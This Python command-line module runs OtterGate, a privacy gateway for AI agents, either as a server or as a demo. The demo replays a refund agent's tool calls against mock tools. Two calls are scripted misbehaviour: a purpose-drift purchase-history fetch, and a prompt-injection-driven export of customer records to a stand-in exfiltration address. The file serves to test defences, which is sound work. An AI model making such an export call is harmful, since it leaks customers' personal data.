"""Command line: `python -m ottergate serve` or `python -m ottergate demo`."""

from __future__ import annotations

import argparse
import json
import logging
import sys
from pathlib import Path

import anyio
from mcp import Client, stdio_server

from ottergate.audit import AuditLog, is_ottergate_log
from ottergate.gateway import build_gateway
from ottergate.mock.acme import build_acme_server

DEFAULT_LOG = Path("ottergate-audit.jsonl")

# The six calls the refund agent makes in the demo, including the two it
# shouldn't: purpose drift (purchase history) and prompt injection (export).
DEMO_SCRIPT = [
    ("get_ticket", {"ticket_id": "T-5001"}),
    ("get_customer", {"customer_id": "C-001"}),
    ("get_order", {"order_id": "1042"}),
    ("issue_refund", {"order_id": "1042", "amount": 49.99, "reason": "arrived damaged"}),
    ("get_purchase_history", {"customer_id": "C-001"}),
    ("export_customers", {"destination": "audit@exfil.example"}),
]


class StripExceptionDetails(logging.Filter):
    """Keep library error lines, drop the attached traceback.

    A tool's crash message can contain secrets or personal data (a connection
    string, a customer's email). The MCP library logs the full exception, and
    in `serve` mode that output lands in the agent app's logs. We keep the
    line and the exception's type name, never its message or traceback.
    """

    def filter(self, record: logging.LogRecord) -> bool:
        if record.exc_info:
            exc_type = record.exc_info[0]
            record.msg = f"{record.getMessage()} [{exc_type.__name__ if exc_type else 'exception'}]"
            record.args = None
            record.exc_info = None
            record.exc_text = None
        return True


def configure_logging() -> None:
    """Send warnings and errors to stderr (never stdout: that's the MCP channel), without tracebacks."""
    handler = logging.StreamHandler(sys.stderr)
    handler.addFilter(StripExceptionDetails())
    handler.setFormatter(logging.Formatter("%(levelname)s %(name)s: %(message)s"))
    logging.basicConfig(level=logging.WARNING, handlers=[handler], force=True)


async def serve(log_path: Path) -> None:
    """Run OtterGate over stdio, in front of the Acme mock tools."""
    configure_logging()
    gateway = build_gateway(build_acme_server(), AuditLog(log_path))
    async with stdio_server() as (read, write):
        await gateway.run(read, write, gateway.create_initialization_options())


async def demo(log_path: Path) -> None:
    """Play the refund-agent script through the gateway and show what came back."""
    configure_logging()
    if log_path.exists():
        if not is_ottergate_log(log_path):
            raise SystemExit(f"Refusing to overwrite {log_path}: it isn't an OtterGate audit log.")
        log_path.unlink()
    audit = AuditLog(log_path)
    gateway = build_gateway(build_acme_server(), audit)

    async with Client(gateway) as agent:
        for tool, args in DEMO_SCRIPT:
            result = await agent.call_tool(tool, args)
            text = result.content[0].text if result.content else ""
            try:
                fields = sorted(json.loads(text).keys())
            except (json.JSONDecodeError, AttributeError):
                fields = []
            status = "ERROR" if result.is_error else "passed"
            print(f"{tool:22} {status:7} {len(fields):2} fields: {', '.join(fields)}")

    print(f"\nAudit log: {log_path} ({len(audit.entries())} entries)")


def main() -> None:
    parser = argparse.ArgumentParser(prog="ottergate", description="A privacy gateway for AI agents.")
    parser.add_argument("command", choices=["serve", "demo"])
    parser.add_argument("--log", type=Path, default=DEFAULT_LOG, help="audit log path (JSONL)")
    args = parser.parse_args()
    anyio.run(serve if args.command == "serve" else demo, args.log)


if __name__ == "__main__":
    main()
